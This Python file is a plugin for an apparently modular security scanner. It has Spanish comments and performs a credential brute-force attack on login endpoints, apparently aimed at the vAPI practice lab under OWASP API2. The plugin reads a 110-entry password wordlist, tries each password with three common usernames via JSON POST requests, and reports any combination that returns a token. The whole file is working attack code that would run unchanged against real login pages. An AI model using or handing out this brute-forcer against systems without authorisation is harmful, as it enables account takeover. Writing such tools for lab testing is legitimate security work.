import requests
import os
from core.base_plugin import BasePlugin

class BruteForcePlugin(BasePlugin):
    def __init__(self):
        super().__init__(
            name="Auth Brute Force Scanner",
            description="Ataque de diccionario basado en el top 110 de SecLists (OWASP API2)",
            risk_level="High"
        )

    def run(self, url):
        findings = []
        if "login" not in url.lower():
            return findings

        # Ruta al archivo de diccionario
        wordlist_path = os.path.join("data", "best110.txt")
        
        if not os.path.exists(wordlist_path):
            print(f"    [!] Error: No se encontró el diccionario en {wordlist_path}")
            return findings

        print(f"    [*] Cargando diccionario y probando contra: {url}")
        
        # Leemos el archivo línea por línea
        with open(wordlist_path, "r") as f:
            passwords = [line.strip() for line in f]

        users = ["admin", "vapi", "user"] # Usuarios comunes para vAPI

        for user in users:
            for pwd in passwords:
                try:
                    # En vAPI el login suele ser un JSON POST
                    response = requests.post(url, json={"username": user, "password": pwd}, timeout=1)
                    
                    # Un 200 OK con un token en el cuerpo confirma el éxito
                    if response.status_code == 200 and ("token" in response.text.lower()):
                        findings.append({
                            "msg": f"¡ACCESO CONCEDIDO! Usuario: {user} | Password: {pwd}",
                            "url": url,
                            "status": 200
                        })
                        return findings # Éxito encontrado, detenemos el escaneo
                except:
                    continue
        return findings